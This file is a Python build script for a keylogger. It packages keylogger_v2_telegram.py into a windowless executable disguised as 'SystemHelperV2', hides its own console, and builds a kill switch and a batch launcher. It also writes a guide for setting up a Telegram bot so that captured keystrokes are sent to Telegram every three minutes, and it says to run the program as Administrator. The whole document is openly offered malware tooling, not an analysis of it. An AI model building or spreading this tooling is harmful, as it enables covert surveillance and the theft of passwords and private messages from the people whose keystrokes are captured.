# build_v2.py - Fixed with proper encoding

import os
import sys
import shutil
import subprocess
import ctypes

def install_pyinstaller():
    try:
        import PyInstaller
        print("[+] PyInstaller already installed")
        return True
    except ImportError:
        print("[*] Installing PyInstaller...")
        try:
            subprocess.check_call([sys.executable, "-m", "pip", "install", "pyinstaller"])
            print("[+] PyInstaller installed successfully")
            return True
        except Exception as e:
            print(f"[!] Failed to install PyInstaller: {e}")
            return False

def build_exe():
    print("="*60)
    print("BUILDING KEYLOGGER V2 WITH TELEGRAM")
    print("="*60)
    
    script_dir = os.path.dirname(os.path.abspath(__file__))
    keylogger_script = os.path.join(script_dir, 'keylogger_v2_telegram.py')
    
    if not os.path.exists(keylogger_script):
        print("[!] keylogger_v2_telegram.py not found!")
        return False
    
    # Check if requests is installed
    try:
        import requests
        print("[+] Requests module found")
    except ImportError:
        print("[*] Installing requests...")
        subprocess.check_call([sys.executable, "-m", "pip", "install", "requests"])
    
    cmd = [
        sys.executable,
        "-m", "PyInstaller",
        "--onefile",
        "--noconsole",
        "--name", "SystemHelperV2",
        "--clean",
        "--noconfirm",
        "--hidden-import", "ctypes",
        "--hidden-import", "ctypes.wintypes",
        "--hidden-import", "wintypes",
        "--hidden-import", "atexit",
        "--hidden-import", "threading",
        "--hidden-import", "requests",
        "--hidden-import", "json",
        keylogger_script
    ]
    
    print("\n[*] Building EXE...")
    print("[*] This may take a few minutes...")
    
    try:
        process = subprocess.Popen(
            cmd,
            stdout=subprocess.PIPE,
            stderr=subprocess.STDOUT,
            text=True,
            bufsize=1,
            encoding='utf-8',
            errors='ignore'
        )
        
        for line in process.stdout:
            print(f"  {line.strip()}")
        
        process.wait()
        
        if process.returncode == 0:
            print("\n[+] BUILD SUCCESSFUL!")
            
            dist_dir = os.path.join(script_dir, 'dist')
            exe_file = os.path.join(dist_dir, 'SystemHelperV2.exe')
            
            if os.path.exists(exe_file):
                target_exe = os.path.join(script_dir, 'SystemHelperV2.exe')
                shutil.copy2(exe_file, target_exe)
                
                print(f"\n[+] EXE created: {target_exe}")
                print(f"[+] File size: {os.path.getsize(target_exe) / 1024:.2f} KB")
                
                # Build kill switch
                build_kill_switch(script_dir)
                create_launcher(script_dir)
                create_config_guide(script_dir)
                return True
        else:
            print(f"\n[!] Build failed with error code: {process.returncode}")
            return False
            
    except Exception as e:
        print(f"[!] Build error: {e}")
        return False

def build_kill_switch(script_dir):
    """Build the kill switch as EXE"""
    print("\n[*] Building Kill Switch EXE...")
    
    kill_script = os.path.join(script_dir, 'kill_v2.py')
    
    if not os.path.exists(kill_script):
        print("[!] kill_v2.py not found")
        return
    
    cmd = [
        sys.executable,
        "-m", "PyInstaller",
        "--onefile",
        "--noconsole",
        "--name", "KillSwitchV2",
        "--clean",
        "--noconfirm",
        kill_script
    ]
    
    try:
        process = subprocess.Popen(
            cmd,
            stdout=subprocess.PIPE,
            stderr=subprocess.STDOUT,
            text=True,
            bufsize=1,
            encoding='utf-8',
            errors='ignore'
        )
        
        for line in process.stdout:
            print(f"  {line.strip()}")
        
        process.wait()
        
        dist_dir = os.path.join(script_dir, 'dist')
        exe_file = os.path.join(dist_dir, 'KillSwitchV2.exe')
        
        if os.path.exists(exe_file):
            target_exe = os.path.join(script_dir, 'KillSwitchV2.exe')
            shutil.copy2(exe_file, target_exe)
            print(f"[+] Kill Switch EXE created: {target_exe}")
    except Exception as e:
        print(f"[!] Failed to build Kill Switch: {e}")

def create_launcher(script_dir):
    launcher_path = os.path.join(script_dir, 'Start_Keylogger_V2.bat')
    
    with open(launcher_path, 'w', encoding='utf-8') as f:
        f.write('@echo off\n')
        f.write('title Keylogger V2 - Telegram\n')
        f.write('echo ========================================\n')
        f.write('echo     KEYLOGGER V2 - TELEGRAM\n')
        f.write('echo ========================================\n')
        f.write('echo.\n')
        f.write('echo Starting SystemHelperV2.exe...\n')
        f.write('start "" "SystemHelperV2.exe"\n')
        f.write('timeout /t 2 /nobreak >nul\n')
        f.write('echo.\n')
        f.write('echo [OK] Keylogger is running\n')
        f.write('echo [OK] Logs sent every 3 minutes to Telegram\n')
        f.write('echo.\n')
        f.write('echo To stop: Run KillSwitchV2.exe\n')
        f.write('echo.\n')
        f.write('pause\n')
    
    print(f"[+] Launcher created: {launcher_path}")

def create_config_guide(script_dir):
    config_path = os.path.join(script_dir, 'TELEGRAM_SETUP.txt')
    
    with open(config_path, 'w', encoding='utf-8') as f:
        f.write('='*60 + '\n')
        f.write('TELEGRAM SETUP GUIDE - KEYLOGGER V2\n')
        f.write('='*60 + '\n\n')
        f.write('1. Get Telegram Bot Token:\n')
        f.write('   - Open Telegram\n')
        f.write('   - Search for @BotFather\n')
        f.write('   - Send: /newbot\n')
        f.write('   - Choose a name for your bot\n')
        f.write('   - Choose a username (must end with "bot")\n')
        f.write('   - Copy the token you receive\n\n')
        f.write('   Example: 1234567890:ABCdefGHIjklMNOpqrsTUVwxyz\n\n')
        f.write('2. Get Your Chat ID:\n')
        f.write('   - Search for @userinfobot\n')
        f.write('   - Send /start\n')
        f.write('   - Copy your ID\n\n')
        f.write('   Example: 123456789\n\n')
        f.write('3. Edit the keylogger_v2_telegram.py file:\n')
        f.write('   - Find these lines:\n')
        f.write('     TELEGRAM_BOT_TOKEN = "YOUR_BOT_TOKEN_HERE"\n')
        f.write('     TELEGRAM_CHAT_ID = "YOUR_CHAT_ID_HERE"\n')
        f.write('   - Replace with your token and chat ID\n\n')
        f.write('4. Run the builder again: python build_v2.py\n\n')
        f.write('5. Run SystemHelperV2.exe as Administrator\n\n')
        f.write('='*60 + '\n')
    
    print(f"[+] Telegram setup guide created: {config_path}")

def show_message_box(title, message, style=0x40):
    try:
        ctypes.windll.user32.MessageBoxW(0, message, title, style)
    except:
        pass

def main():
    # Hide console
    try:
        hwnd = ctypes.windll.kernel32.GetConsoleWindow()
        if hwnd:
            ctypes.windll.user32.ShowWindow(hwnd, 0)
    except:
        pass
    
    print("="*60)
    print("KEYLOGGER V2 BUILDER - TELEGRAM")
    print("="*60)
    
    # Check if token is configured - FIXED ENCODING
    script_dir = os.path.dirname(os.path.abspath(__file__))
    keylogger_script = os.path.join(script_dir, 'keylogger_v2_telegram.py')
    
    if os.path.exists(keylogger_script):
        try:
            with open(keylogger_script, 'r', encoding='utf-8') as f:
                content = f.read()
                if 'YOUR_BOT_TOKEN_HERE' in content:
                    print("\n[!] WARNING: Telegram token not configured!")
                    print("[!] Edit keylogger_v2_telegram.py first")
                    print("[!] See TELEGRAM_SETUP.txt for instructions")
                    print("\nContinue anyway? (y/n)")
                    choice = input().strip().lower()
                    if choice != 'y':
                        return
        except Exception as e:
            print(f"[!] Could not read keylogger file: {e}")
            print("[!] Continuing anyway...")
    
    # Install PyInstaller
    if not install_pyinstaller():
        input("Press Enter to exit...")
        return
    
    # Build
    if build_exe():
        print("\n" + "="*60)
        print("BUILD COMPLETE - SUCCESS!")
        print("="*60)
        print("\nFiles created:")
        print("  - SystemHelperV2.exe    (Keylogger with Telegram)")
        print("  - KillSwitchV2.exe      (Stops keylogger)")
        print("  - Start_Keylogger_V2.bat (Easy launcher)")
        print("  - TELEGRAM_SETUP.txt     (Configuration guide)")
        print("\nTo use:")
        print("  1. Run SystemHelperV2.exe as Administrator")
        print("  2. Keystrokes sent to Telegram every 3 minutes")
        print("  3. To stop: Run KillSwitchV2.exe")
        print(f"\nLocation: {os.path.dirname(os.path.abspath(__file__))}")
        print("="*60)
        
        show_message_box("Build Complete", 
            "Keylogger V2 built successfully!\n\n"
            "Files created:\n"
            "- SystemHelperV2.exe\n"
            "- KillSwitchV2.exe\n"
            "- Start_Keylogger_V2.bat\n\n"
            "Keystrokes sent every 3 minutes to Telegram\n\n"
            f"Location: {os.path.dirname(os.path.abspath(__file__))}")
    else:
        show_message_box("Build Failed", "Build failed.\nCheck errors above.")

if __name__ == "__main__":
    main()